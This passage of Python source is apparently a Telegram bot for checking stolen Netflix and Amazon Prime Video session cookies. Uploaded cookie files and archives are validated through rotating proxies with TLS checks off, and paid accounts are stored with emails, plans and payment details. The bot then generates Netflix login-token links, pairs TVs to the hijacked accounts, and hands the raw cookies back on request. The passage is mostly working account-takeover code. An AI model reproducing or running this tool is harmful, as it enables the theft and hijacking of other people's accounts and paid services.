    pr = s.post(
        url,
        data={
            "flow": "websiteSignUp",
            "authURL": auth_url,
            "flowMode": "enterTvLoginRendezvousCode",
            "withFields": "tvLoginRendezvousCode,isTvUrl2",
            "code": code,
            "tvLoginRendezvousCode": code,
            "action": "nextAction",
        },
        headers={**hdrs, "Content-Type": "application/x-www-form-urlencoded", "Referer": url, "Origin": "https://www.netflix.com"},
        proxies=proxy,
        timeout=REQUEST_TIMEOUT,
        verify=False,
        allow_redirects=True,
    )
    plain = re.sub(r"<[^>]+>", " ", pr.text or "")
    if TV_SUCCESS_RE.search(pr.url or "") or TV_SUCCESS_RE.search(plain):
        return {"success": True, "final_url": pr.url}
    if TV_ERROR_RE.search(plain):
        return {"success": False, "error": "TV code rejected"}
    return {"success": False, "error": f"HTTP {pr.status_code}"}


def measure_singapore_ping_sync(store: MediaStore) -> List[Dict[str, Any]]:
    targets = [
        ("cf-sin", "https://speed.cloudflare.com/__down?bytes=1024"),
        ("prime-sg", "https://www.primevideo.com"),
        ("nf-edge", "https://www.netflix.com/account/membership"),
    ]
    out = []
    for label, url in targets:
        t0 = time.perf_counter()
        try:
            r = requests.get(url, headers=DEF_HDRS, timeout=10, verify=False)
            ms = round((time.perf_counter() - t0) * 1000, 2)
            ok = r.status_code < 500
            store.log_ping(label, ms, r.status_code, ok)
            out.append({"label": label, "ms": ms, "code": r.status_code, "ok": ok})
        except Exception:
            store.log_ping(label, None, 0, False)
            out.append({"label": label, "ms": None, "code": 0, "ok": False})
    return out


# ---------------------------------------------------------------------------
# Threaded 1-by-1 Queue
# ---------------------------------------------------------------------------
@dataclass
class QueueJob:
    chat_id: int
    message_id: int
    files: List[Path]
    done: asyncio.Event = field(default_factory=asyncio.Event)


class ThreadedMediaQueue:
    def __init__(self, store: MediaStore, workers: int = WORKER_THREADS) -> None:
        self.store = store
        self.pool = ThreadPoolExecutor(max_workers=workers, thread_name_prefix="media-chk")
        self.queue: asyncio.Queue[QueueJob] = asyncio.Queue()
        self.app: Optional[Application] = None
        self._task: Optional[asyncio.Task] = None

    def start(self) -> None:
        if self._task is None:
            self._task = asyncio.create_task(self._runner())

    async def enqueue(self, job: QueueJob) -> None:
        await self.queue.put(job)

    async def _runner(self) -> None:
        loop = asyncio.get_running_loop()
        while True:
            job = await self.queue.get()
            try:
                proxies = load_proxies()
                total = len(job.files)
                p_hits = nf_hits = dropped = bad = 0
                recent: List[str] = []

                for idx, fp in enumerate(job.files, 1):
                    raw = fp.read_text(encoding="utf-8", errors="ignore")
                    if is_netflix_cookie_blob(raw):
                        res = await loop.run_in_executor(self.pool, check_netflix_sync, fp, proxies, self.store)
                        if res["status"] == "HIT":
                            nf_hits += 1
                            recent.append(f"[{idx}/{total}] NF <b>{res['plan_label']}</b> | {res['email']}")
                        elif res["status"] == "FREE_DROPPED":
                            dropped += 1
                            recent.append(f"[{idx}/{total}] NF FREE/DEAD (REMOVED) | {fp.name}")
                        else:
                            bad += 1
                            recent.append(f"[{idx}/{total}] NF BAD | {fp.name}")
                    else:
                        res = await loop.run_in_executor(self.pool, check_prime_sync, fp, proxies)
                        if res["status"] == "HIT":
                            p_hits += 1
                            aid = self.store.upsert_prime(res)
                            recent.append(f"[{idx}/{total}] PRIME HIT #{aid} | {res['user_name']} ({res['country']})")
                        elif res["status"] == "FREE_DROPPED":
                            dropped += 1
                            recent.append(f"[{idx}/{total}] PRIME FREE (REMOVED) | {fp.name}")
                        else:
                            bad += 1
                            recent.append(f"[{idx}/{total}] PRIME BAD | {fp.name}")

                    if idx % 3 == 0 or idx == total:
                        await self._edit(
                            job.chat_id,
                            job.message_id,
                            f"<b>Threaded 1-by-1 Check</b>\n"
                            f"Prime Paid: <code>{p_hits}</code> | NF Paid: <code>{nf_hits}</code> | "
                            f"Dropped: <code>{dropped}</code> | Bad: <code>{bad}</code>\n\n"
                            + "\n".join(recent[-8:]),
                        )
            finally:
                job.done.set()
                self.queue.task_done()

    async def _edit(self, chat_id: int, message_id: int, text: str) -> None:
        if not self.app:
            return
        try:
            await self.app.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id, text=text, parse_mode=ParseMode.HTML
            )
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Keyboards & Formatters
# ---------------------------------------------------------------------------
def kb_countries(kind: str, countries: List[Tuple[str, int]], page: int = 0) -> InlineKeyboardMarkup:
    per_page = 6
    pages = max(1, (len(countries) + per_page - 1) // per_page)
    page = max(0, min(page, pages - 1))
    chunk = countries[page * per_page : (page + 1) * per_page]
    rows: List[List[InlineKeyboardButton]] = []
    for i in range(0, len(chunk), 2):
        rows.append(
            [
                InlineKeyboardButton(f"{code} [{cnt}]", callback_data=f"cty:{kind}:{code}:0")
                for code, cnt in chunk[i : i + 2]
            ]
        )
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Back", callback_data=f"ctypg:{kind}:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"ctypg:{kind}:{page + 1}"))
    if nav:
        rows.append(nav)
    return InlineKeyboardMarkup(rows)


def kb_accounts(kind: str, country: str, rows_data: List[sqlite3.Row], page: int = 0) -> InlineKeyboardMarkup:
    per_page = 6
    pages = max(1, (len(rows_data) + per_page - 1) // per_page)
    page = max(0, min(page, pages - 1))
    chunk = rows_data[page * per_page : (page + 1) * per_page]
    rows: List[List[InlineKeyboardButton]] = []
    for r in chunk:
        label = f"#{r['id']} • {r['email']}" if kind == "nf" else f"#{r['id']} • {r['user_name']}"
        rows.append([InlineKeyboardButton(label[:60], callback_data=f"acc:{kind}:{r['id']}:{country}:{page}")])
    nav = [InlineKeyboardButton("⬅️ Back (Countries)", callback_data=f"ctypg:{kind}:0")]
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Back", callback_data=f"cty:{kind}:{country}:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"cty:{kind}:{country}:{page + 1}"))
    rows.append(nav)
    return InlineKeyboardMarkup(rows)


def kb_nf_detail(acc_id: int, country: str, page: int, tok_info: Dict[str, Any]) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    if tok_info.get("ok"):
        rows.append(
            [
                InlineKeyboardButton("📱 Mobile Login", url=tok_info["mobile"]),
                InlineKeyboardButton("🖥️ PC Login", url=tok_info["pc"]),
            ]
        )
        rows.append(
            [
                InlineKeyboardButton("📺 TV Login", url=tok_info["tv"]),
                InlineKeyboardButton("🔄 Regenerate Token", callback_data=f"nftok:{acc_id}:{country}:{page}"),
            ]
        )
    else:
        rows.append(
            [InlineKeyboardButton("⚡ Generate NFToken", callback_data=f"nftok:{acc_id}:{country}:{page}")]
        )
    rows.append(
        [
            InlineKeyboardButton("📄 Cookie", callback_data=f"ck:nf:{acc_id}"),
            InlineKeyboardButton("⬅️ Back", callback_data=f"cty:nf:{country}:{page}"),
            InlineKeyboardButton("Next ➡️", callback_data=f"accnext:nf:{acc_id}:{country}:{page}"),
        ]
    )
    return InlineKeyboardMarkup(rows)


def kb_prime_detail(acc_id: int, country: str, page: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("📄 Cookie", callback_data=f"ck:prime:{acc_id}"),
                InlineKeyboardButton("⬅️ Back", callback_data=f"cty:prime:{country}:{page}"),
                InlineKeyboardButton("Next ➡️", callback_data=f"accnext:prime:{acc_id}:{country}:{page}"),
            ]
        ]
    )


def fmt_prime_detail(r: sqlite3.Row) -> str:
    return (
        f"<b>Prime Paid Account #{r['id']}</b>\n"
        f"• User: <code>{html.escape(r['user_name'])}</code>\n"
        f"• Country: <code>{r['country']}</code>\n"
        f"• Plan: <code>{html.escape(r['plan'])}</code>\n"
        f"• Expiry: <code>{html.escape(r['expiry'] or 'Active')}</code>\n"
        f"• Payment: <code>{html.escape(r['payment_method'] or 'N/A')}</code>\n"
        f"• Sub ID: <code>{html.escape(r['subscription_id'] or 'N/A')}</code>\n"
        f"• Profiles: <code>{html.escape(r['profiles'] or 'N/A')}</code>"
    )


def fmt_nf_detail(r: sqlite3.Row, tok_info: Dict[str, Any]) -> str:
    lines = [
        f"<b>Netflix Paid Account #{r['id']}</b>",
        f"• Email: <code>{html.escape(r['email'])}</code>",
        f"• Country: <code>{r['country']}</code>",
        f"• Plan: <code>{html.escape(r['plan_label'])}</code> ({html.escape(r['price'] or 'N/A')})",
        f"• Quality / Streams: <code>{html.escape(r['quality'] or 'N/A')}</code> / <code>{html.escape(r['streams'] or 'N/A')}</code>",
        f"• Member Since: <code>{html.escape(r['member_since'] or 'N/A')}</code>",
        f"• Expiry / Next Billing: <code>{html.escape(r['next_billing'] or 'N/A')}</code>",
        f"• Profiles: <code>{html.escape(r['profiles'] or 'N/A')}</code>",
    ]
    if tok_info.get("ok"):
        lines.extend(
            [
                "",
                "<b>NFToken Login Links:</b>",
                f"• Valid Till: <code>{html.escape(tok_info['expires_utc'])}</code>",
                f"• Mobile: {tok_info['mobile']}",
                f"• PC: {tok_info['pc']}",
                f"• TV: {tok_info['tv']}",
            ]
        )
    else:
        lines.append(f"• NFToken: <code>{html.escape(tok_info.get('error', 'Unavailable'))}</code>")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Bot Command & Callback Handlers
# ---------------------------------------------------------------------------
def auth_ok(update: Update) -> bool:
    if not ALLOWED_USER_IDS:
        return True
    u = update.effective_user
    return bool(u and u.id in ALLOWED_USER_IDS)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    p_cnt = sum(c for _, c in store.list_countries("prime"))
    nf_cnt = sum(c for _, c in store.list_countries("nf"))
    await update.message.reply_text(
        f"<b>Render Singapore Media Bot</b>\n"
        f"• Prime Paid: <code>{p_cnt}</code> | Netflix Paid: <code>{nf_cnt}</code>\n"
        f"• Webhook: <code>{html.escape(build_webhook_endpoint() or 'polling')}</code>\n"
        f"• Commands: /primeaccounts, /nfaccounts, /primetv, /nftv, /ping, /clearfree",
        parse_mode=ParseMode.HTML,
    )


async def cmd_ping(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    loop = asyncio.get_running_loop()
    res = await loop.run_in_executor(None, measure_singapore_ping_sync, store)
    lines = ["<b>Singapore Ping (Stored)</b>"] + [
        f"• <code>{x['label']}</code>: <b>{x['ms']} ms</b>" if x["ok"] else f"• <code>{x['label']}</code>: <b>ERR</b>"
        for x in res
    ]
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_primeaccounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    countries = store.list_countries("prime")
    if not countries:
        await update.message.reply_text("No paid Prime accounts stored.")
        return
    await update.message.reply_text(
        "<b>Prime Paid Accounts — Select Country:</b>",
        reply_markup=kb_countries("prime", countries, 0),
        parse_mode=ParseMode.HTML,
    )


async def cmd_nfaccounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    countries = store.list_countries("nf")
    if not countries:
        await update.message.reply_text("No paid Netflix accounts stored.")
        return
    await update.message.reply_text(
        "<b>Netflix Paid Accounts — Select Country:</b>",
        reply_markup=kb_countries("nf", countries, 0),
        parse_mode=ParseMode.HTML,
    )


async def cmd_clearfree(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    removed = store.purge_non_paid_nf()
    await update.message.reply_text(f"Purged <code>{removed}</code> non-paid NF records.", parse_mode=ParseMode.HTML)


async def cmd_primetv(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/primetv CODE6</code>", parse_mode=ParseMode.HTML)
        return
    code = re.sub(r"[^A-Za-z0-9]", "", context.args[0]).upper()
    store: MediaStore = context.bot_data["store"]
    rows_data = list(store.list_all_prime())
    if not rows_data:
        await update.message.reply_text("No paid Prime accounts available.")
        return
    msg = await update.message.reply_text(f"Activating Prime TV <code>{code}</code>...", parse_mode=ParseMode.HTML)
    proxies = load_proxies()
    loop = asyncio.get_running_loop()
    random.shuffle(rows_data)
    for row in rows_data:
        proxy = random.choice(proxies) if proxies else None
        res = await loop.run_in_executor(None, pair_prime_tv_sync, row["raw_cookie"], code, proxy)
        if res.get("success"):
            await msg.edit_text(
                f"<b>Prime TV Activated</b>\n• Code: <code>{code}</code>\n• Account: #{row['id']} ({row['country']})",
                parse_mode=ParseMode.HTML,
            )
            return
    await msg.edit_text(f"Could not activate Prime TV <code>{code}</code>.", parse_mode=ParseMode.HTML)


async def cmd_nftv(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/nftv CODE8</code>", parse_mode=ParseMode.HTML)
        return
    code = re.sub(r"\D", "", context.args[0])
    if len(code) != 8:
        await update.message.reply_text("Netflix TV code must be 8 digits.")
        return
    store: MediaStore = context.bot_data["store"]
    rows_data = list(store.list_all_nf())
    if not rows_data:
        await update.message.reply_text("No paid Netflix accounts available.")
        return
    msg = await update.message.reply_text(f"Activating Netflix TV <code>{code}</code>...", parse_mode=ParseMode.HTML)
    proxies = load_proxies()
    loop = asyncio.get_running_loop()
    random.shuffle(rows_data)
    for row in rows_data:
        proxy = random.choice(proxies) if proxies else None
        res = await loop.run_in_executor(None, pair_nf_tv_sync, row["raw_cookie"], code, proxy)
        if res.get("success"):
            await msg.edit_text(
                f"<b>Netflix TV Activated</b>\n• Code: <code>{code}</code>\n• Account: #{row['id']} ({html.escape(row['email'])})",
                parse_mode=ParseMode.HTML,
            )
            return
    await msg.edit_text(f"Could not activate Netflix TV <code>{code}</code>.", parse_mode=ParseMode.HTML)


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    doc: Optional[Document] = update.message.document
    if not doc:
        return
    fname = doc.file_name or "upload.txt"
    ext = Path(fname).suffix.lower()
    if ext not in (COOKIE_EXTS | {".zip", ".rar"}):
        await update.message.reply_text("Send .txt, .cookie, .json, .zip, or .rar.")
        return
    upload_path = UPLOAD_DIR / f"{int(time.time())}_{sanitize_name(fname)}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(upload_path))

    status_msg = await update.message.reply_text(f"Queued <code>{html.escape(fname)}</code>...", parse_mode=ParseMode.HTML)
    if ext in {".zip", ".rar"}:
        try:
            files = extract_archive_files(upload_path, EXTRACT_DIR / f"job_{int(time.time())}_{upload_path.stem}")
        except Exception as ex:
            await status_msg.edit_text(f"Extract error: <code>{html.escape(str(ex))}</code>", parse_mode=ParseMode.HTML)
            return
    else:
        files = [upload_path]

    if not files:
        await status_msg.edit_text("No cookie files found inside upload.")
        return

    queue: ThreadedMediaQueue = context.bot_data["queue"]
    await queue.enqueue(QueueJob(chat_id=update.effective_chat.id, message_id=status_msg.message_id, files=files))


async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q: Optional[CallbackQuery] = update.callback_query
    if not q or not q.data:
        return
    await q.answer()
    store: MediaStore = context.bot_data["store"]
    parts = q.data.split(":")
    act = parts[0]

    if act == "ctypg":
        kind, page = parts[1], int(parts[2])
        countries = store.list_countries(kind)
        await q.edit_message_text(
            f"<b>{kind.upper()} Paid Accounts — Select Country:</b>",
            reply_markup=kb_countries(kind, countries, page),
            parse_mode=ParseMode.HTML,
        )
    elif act == "cty":
        kind, country, page = parts[1], parts[2], int(parts[3])
        rows_data = store.list_accounts_by_country(kind, country)
        await q.edit_message_text(
            f"<b>{kind.upper()} — {country}</b>",
            reply_markup=kb_accounts(kind, country, rows_data, page),
            parse_mode=ParseMode.HTML,
        )
    elif act in ("acc", "accnext"):
        kind, acc_id, country, page = parts[1], int(parts[2]), parts[3], int(parts[4])
        rows_data = store.list_accounts_by_country(kind, country)
        ids = [int(r["id"]) for r in rows_data]
        if act == "accnext" and ids and acc_id in ids:
            acc_id = ids[(ids.index(acc_id) + 1) % len(ids)]
        row = store.get_account(kind, acc_id)
        if not row:
            await q.edit_message_text("Account not found.")
            return
        if kind == "nf":
            loop = asyncio.get_running_loop()
            proxies = load_proxies()
            tok_info = await loop.run_in_executor(None, resolve_nf_token_info, store, row, proxies, False)
            row = store.get_account("nf", acc_id) or row
            await q.edit_message_text(
                fmt_nf_detail(row, tok_info),
                reply_markup=kb_nf_detail(acc_id, country, page, tok_info),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        else:
            await q.edit_message_text(
                fmt_prime_detail(row),
                reply_markup=kb_prime_detail(acc_id, country, page),
                parse_mode=ParseMode.HTML,
            )
    elif act == "nftok":
        acc_id, country, page = int(parts[1]), parts[2], int(parts[3])
        row = store.get_account("nf", acc_id)
        if not row:
            return
        loop = asyncio.get_running_loop()
        proxies = load_proxies()
        tok_info = await loop.run_in_executor(None, resolve_nf_token_info, store, row, proxies, True)
        row = store.get_account("nf", acc_id) or row
        if tok_info.get("ok"):
            await q.edit_message_text(
                fmt_nf_detail(row, tok_info),
                reply_markup=kb_nf_detail(acc_id, country, page, tok_info),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        else:
            await q.message.reply_text(
                f"NFToken error: <code>{html.escape(tok_info.get('error', 'Failed'))}</code>",
                parse_mode=ParseMode.HTML,
            )
    elif act == "ck":
        kind, acc_id = parts[1], int(parts[2])
        row = store.get_account(kind, acc_id)
        if not row:
            return
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8") as tf:
            tf.write(row["raw_cookie"])
            tmp = tf.name
        try:
            await q.message.reply_document(
                document=open(tmp, "rb"),
                filename=f"{kind.upper()}-{acc_id}-{row['country']}-PAID.txt",
                caption=f"Cookie for {kind.upper()} #{acc_id}",
            )
        finally:
            Path(tmp).unlink(missing_ok=True)


async def post_init(app: Application) -> None:
    ensure_dirs()
    store = MediaStore(DB_PATH)
    queue = ThreadedMediaQueue(store, workers=WORKER_THREADS)
    queue.app = app
    queue.start()
    app.bot_data["store"] = store
    app.bot_data["queue"] = queue

    await app.bot.set_my_commands(BOT_COMMANDS)
    endpoint = build_webhook_endpoint()
    if endpoint:
        kwargs: Dict[str, Any] = {"url": endpoint, "drop_pending_updates": True}
        if WEBHOOK_SECRET:
            kwargs["secret_token"] = WEBHOOK_SECRET
        await app.bot.set_webhook(**kwargs)

    loop = asyncio.get_running_loop()
    await loop.run_in_executor(None, measure_singapore_ping_sync, store)


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required.")
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("ping", cmd_ping))
    app.add_handler(CommandHandler("primeaccounts", cmd_primeaccounts))
    app.add_handler(CommandHandler("nfaccounts", cmd_nfaccounts))
    app.add_handler(CommandHandler("primetv", cmd_primetv))
    app.add_handler(CommandHandler("nftv", cmd_nftv))
    app.add_handler(CommandHandler("clearfree", cmd_clearfree))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(CallbackQueryHandler(handle_callback))

    endpoint = build_webhook_endpoint()
    if endpoint:
        kwargs: Dict[str, Any] = {
            "listen": "0.0.0.0",
            "port": PORT,
            "url_path": WEBHOOK_PATH,
            "webhook_url": endpoint,
            "drop_pending_updates": True,
        }
        if WEBHOOK_SECRET:
            kwargs["secret_token"] = WEBHOOK_SECRET
        app.run_webhook(**kwargs)
    else:
        app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
